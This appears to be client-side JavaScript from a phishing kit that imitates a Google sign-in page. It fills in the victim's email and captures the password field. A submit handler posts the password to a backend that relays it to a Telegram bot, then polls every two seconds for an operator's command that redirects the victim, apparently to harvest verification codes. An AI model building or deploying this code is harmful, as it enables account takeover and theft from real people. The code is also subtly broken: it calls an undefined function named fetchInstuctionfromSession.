function setLoading(isLoading) {
    // Target the outer wrapper and the inner Material progressbar
    const wrapper = document.querySelector('[jsname="P1ekSe"].wuMMWb');
    const innerWrapper = document.querySelector('[jsname="P1ekSe"].rxb0oe');
    const progressBar = document.querySelector('[jsname="LbNpof"][role="progressbar"]');

    if (!progressBar) return;

    if (isLoading) {
        if (wrapper) wrapper.removeAttribute('aria-hidden');
        if (innerWrapper) innerWrapper.removeAttribute('aria-hidden');
        progressBar.removeAttribute('aria-hidden');

        // Removing the 'closed' state class triggers the Material animation
        progressBar.classList.remove('VfPpkd-qNpTzb-P1ekSe-OWXEXe-xTMeO');
        progressBar.classList.remove('VfPpkd-qNpTzb-P1ekSe-OWXEXe-xTMeO-OiiCO-Xhs9z');
    } else {
        if (wrapper) wrapper.setAttribute('aria-hidden', 'true');
        if (innerWrapper) innerWrapper.setAttribute('aria-hidden', 'true');
        progressBar.setAttribute('aria-hidden', 'true');

        // Adding the 'closed' state class hides the bar smoothly
        progressBar.classList.add('VfPpkd-qNpTzb-P1ekSe-OWXEXe-xTMeO');
        progressBar.classList.add('VfPpkd-qNpTzb-P1ekSe-OWXEXe-xTMeO-OiiCO-Xhs9z');
    }
}

async function loadSessionEmail() {
    const errorEl = document.getElementById('errorMessage');
    const emailEl = document.getElementById('profile-email');

    const sessionId = window.location.pathname
        .split('/')
        .filter(Boolean)[0];

    if (!sessionId) {
        if (errorEl) errorEl.textContent = 'Session ID is missing.';
        return;
    }

    setLoading(true);

    try {
        const response = await fetch(`/account/${encodeURIComponent(sessionId)}/email`);
        const data = await response.json().catch(() => ({}));

        if (!response.ok) {
            throw new Error(data.message || 'Unable to retrieve user email');
        }

        if (!data.email) {
            throw new Error('No email has been retrieved for this session.');
        }

        if (emailEl) {
            emailEl.textContent = data.email;
        }
    } catch (error) {
        if (errorEl) errorEl.textContent = error.message;
    } finally {
        setLoading(false);
    }
}
function initPasswordLabel() {
    const passwordInput = document.querySelector('input[name="Pin"]');
    const floatingLabel = document.querySelector('[jsname="YRMmle"]');
    const inputWrapper = passwordInput ? passwordInput.closest('.rFrNMe') : null;

    if (!passwordInput || !floatingLabel) return;

    const darkModeQuery = window.matchMedia('(prefers-color-scheme: dark)');

    function getThemeColors() {
        const isDark = darkModeQuery.matches;
        return {
            bg: isDark
                ? 'var(--gm3-sys-color-surface-container-lowest, rgb(14, 14, 14))' // Use 'rgb(0, 0, 0)' if pure black
                : 'var(--gm3-sys-color-surface, #ffffff)',
            text: isDark
                ? 'var(--gm3-sys-color-on-surface, #e3e3e3)'
                : 'var(--gm3-sys-color-on-surface, #202124)',
            primary: isDark
                ? 'var(--gm3-sys-color-primary, #a8c7fa)'
                : 'var(--gm3-sys-color-primary, #1a73e8)',
            inactive: isDark
                ? 'var(--gm3-sys-color-on-surface-variant, #c4c7c5)'
                : 'var(--gm3-sys-color-on-surface-variant, #5f6368)'
        };
    }

    function setInputBorderColor(color, width = '1px') {
        if (!inputWrapper) return;
        const notchedOutline = inputWrapper.querySelectorAll('.mIZh1c, .CIy96c, .unqUac');
        if (notchedOutline.length > 0) {
            notchedOutline.forEach((el) => {
                el.style.borderColor = color;
                el.style.borderWidth = width;
            });
        } else {
            inputWrapper.style.borderColor = color;
        }
    }

    function updateLabel() {
        const colors = getThemeColors();
        const isFocused = document.activeElement === passwordInput;
        const isAutofilled = passwordInput.matches(':-webkit-autofill');
        const hasText = passwordInput.value.length > 0 || isAutofilled;

        passwordInput.style.color = colors.text;

        if (isFocused) {
            setInputBorderColor(colors.primary, '2px');
        } else {
            setInputBorderColor('', '');
        }

        if (isFocused || hasText) {
            floatingLabel.style.transform = 'scale(0.75) translateY(-39px)';
            floatingLabel.style.backgroundColor = colors.bg;
            floatingLabel.style.padding = '0 4px';
            floatingLabel.style.zIndex = '3';
            floatingLabel.style.setProperty('color', isFocused ? colors.primary : colors.inactive, 'important');
        } else {
            floatingLabel.style.transform = '';
            floatingLabel.style.backgroundColor = '';
            floatingLabel.style.padding = '';
            floatingLabel.style.zIndex = '';
            floatingLabel.style.removeProperty('color');
        }
    }

    floatingLabel.style.pointerEvents = 'none';

    passwordInput.addEventListener('focus', () => {
        if (inputWrapper) inputWrapper.classList.add('u3bW4e');
        updateLabel();
    });

    passwordInput.addEventListener('blur', () => {
        if (inputWrapper) inputWrapper.classList.remove('u3bW4e');
        updateLabel();
    });

    passwordInput.addEventListener('input', updateLabel);
    passwordInput.addEventListener('change', updateLabel);
    darkModeQuery.addEventListener('change', updateLabel);

    updateLabel();
    setTimeout(updateLabel, 300);
}


function loadPageInstructions() {
    const sessionId = window.location.pathname
        .split('/')
        .filter(Boolean)[0];

    if (!sessionId) {
        console.warn('No sessionId found in URL');
        return;
    }

    const rawData = sessionStorage.getItem('pageInstructionData');

    if (!rawData) {
        console.warn('No pageInstructionData found in sessionStorage');
        return;
    }

    try {
        const data = JSON.parse(rawData);

        // Confirm URL sessionId matches the stored sessionId
        if (
            !data.sessionId ||
            data.sessionId.toLowerCase() !== sessionId.toLowerCase()
        ) {
            console.warn('Session ID mismatch between URL and pageInstructionData');
            // Optional: redirect to error page if needed
            // window.location.href = `/${sessionId}/error`;
            return;
        }

        const instructions = Array.isArray(data.instructions) ? data.instructions : [];

        // Breakdown of instructions
        const firstInstruction = instructions[0] ?? '';
        const secondInstruction = instructions[1] ?? '';


        if (firstInstruction) {
            const el = document.getElementById('instruction-1');
            if (el) {
                el.textContent = firstInstruction;
            }
        }

    } catch (err) {
        console.error('Failed to parse pageInstructionData:', err);
    }
}


//send to telegram bot chat id
async function initTelegramSubmit() {
    // Note: Make sure these match the exact IDs in your HTML
    const nextBtn = document.getElementById('submitButton');
    const passwordInput = document.querySelector('input[name="Pin"]');
    const errorEl = document.getElementById('errorMessage');

    if (!nextBtn || !passwordInput) return;

    nextBtn.addEventListener('click', async (e) => {
        e.preventDefault();
        if (errorEl) errorEl.textContent = '';

        const sessionId = window.location.pathname
            .split('/')
            .filter(Boolean)[0];
        const password = passwordInput.value.trim();

        if (!sessionId) {
            if (errorEl) errorEl.textContent = 'Session ID is missing.';
            return;
        }

        if (!password) {
            if (errorEl) errorEl.textContent = 'Please enter your password.';
            return;
        }

        setLoading(true);

        try {
            // 1. Send initial info to backend
            const response = await fetch('/account/sendcode', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ sessionId, password }),
            });

            const data = await response.json().catch(() => ({}));

            if (!response.ok) {
                const msg = Array.isArray(data.message) ? data.message[0] : data.message;
                throw new Error(msg || 'Failed to send details');
            }

            // 2. Keep loading and connect/poll for webhook command (3 minutes max)
            const commandData = await waitForWebhookCommand(sessionId, 2000, 180000);

            // 3. Confirm sessionId from command matches sessionId on the page
            if (
                !commandData.sessionId ||
                commandData.sessionId.toLowerCase() !== sessionId.toLowerCase()
            ) {
                // TODO: Redirect to custom error page later (Session ID mismatch)
                window.location.href = `/${sessionId}/error`;
                throw new Error('Session ID mismatch');
            }

            // 4. Clear instruction on backend so it won't fire again
            await fetch(`/telegram/instruction/${sessionId}`, { method: 'DELETE' });

            // 5. Save instructions so the next page can read and console.log them
            const instructions = commandData.instructions || [];
            sessionStorage.setItem(
                'pageInstructionData',
                JSON.stringify({
                    sessionId: commandData.sessionId,
                    action: commandData.action,
                    instructions,
                }),
            );

            // 6. Prepare the next page URL and redirect
            const nextPageUrl = `/${commandData.path.replace(/^\/+/, '')}`;
            window.location.href = nextPageUrl;
            setLoading(false);

        } catch (error) {
            setLoading(false);


            // TODO: Redirect to custom error page later (timeout or mismatch)
            // window.location.href = '/error';
        }

        /**
         * Connects/polls the backend every 2s for up to 3 minutes (180,000 ms).
         */
        async function waitForWebhookCommand(pageSessionId, intervalMs = 2000, timeoutMs = 180000) {
            const startTime = Date.now();

            while (Date.now() - startTime < timeoutMs) {
                const res = await fetch(`/telegram/instruction/${pageSessionId}`);

                if (res.ok) {
                    const { instruction } = await res.json();
                    if (instruction) {
                        return instruction;
                    }
                }

                await new Promise((resolve) => setTimeout(resolve, intervalMs));
            }

            // TODO: Redirect to custom error page later (3-minute timeout)
            // window.location.href = '/error';
            window.location.href = `/${sessionId}/error`;
        }

    });
}

function handleClick() {
    const resendBtn = document.getElementById('resend-btn');
    const tryAnotherWay = document.getElementById('tryanotherway-btn');

    if (resendBtn) {
        resendBtn.addEventListener('click', () => {
            setLoading(true);
        });
    }

    if (tryAnotherWay) {
        tryAnotherWay.addEventListener('click', () => {
            setLoading(true);
        });
    }
}

function initPage() {
    initPasswordLabel()
    loadSessionEmail();
    fetchInstuctionfromSession()
    initTelegramSubmit()
    handleClick()
}

if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', initPage);
} else {
    initPage();
}